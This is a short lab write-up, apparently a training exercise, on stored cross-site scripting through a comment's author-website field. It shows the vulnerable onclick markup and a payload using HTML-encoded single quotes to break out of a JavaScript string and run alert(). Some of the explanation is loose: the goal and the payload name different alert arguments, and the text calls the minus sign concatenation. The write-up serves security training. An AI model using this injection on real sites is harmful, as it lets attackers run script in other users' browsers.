## Lab: Stored XSS into onclick event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped

When posting a comment in a blog entering a website of the user who posted, the comment looks like:

![alt text](george.png)

If the user is clicked, it takes you to the website of the user.

### Vulnerability
The `HTML` looks like:
```html
<a id="author" href="http://www.macs.com" onclick="var tracker={track(){}};tracker.track('http://www.macs.com');">George</a>
```

### Attack
Craft a `URL` that will trigger `alert(0)`

`http://www.macs.com?&apos;-alert(1)-&apos;`

1. The above `URL` contains `?` beacuse the `URL` string is applied escaping, by appending `?` first, the rest of the string won't be escaped.
2. `&apos;` is `HTML`

```html
<a id="author" href="http://www.macs.com?'-alert(1)-'" onclick="var tracker={track(){}};tracker.track('http://www.macs.com?'-alert(1)-'');">George</a>
```
where:
```js
var tracker={
    track(){}
};
tracker.track('http://www.macs.com?'-alert(1)-'');
```
`-` is used to concatenate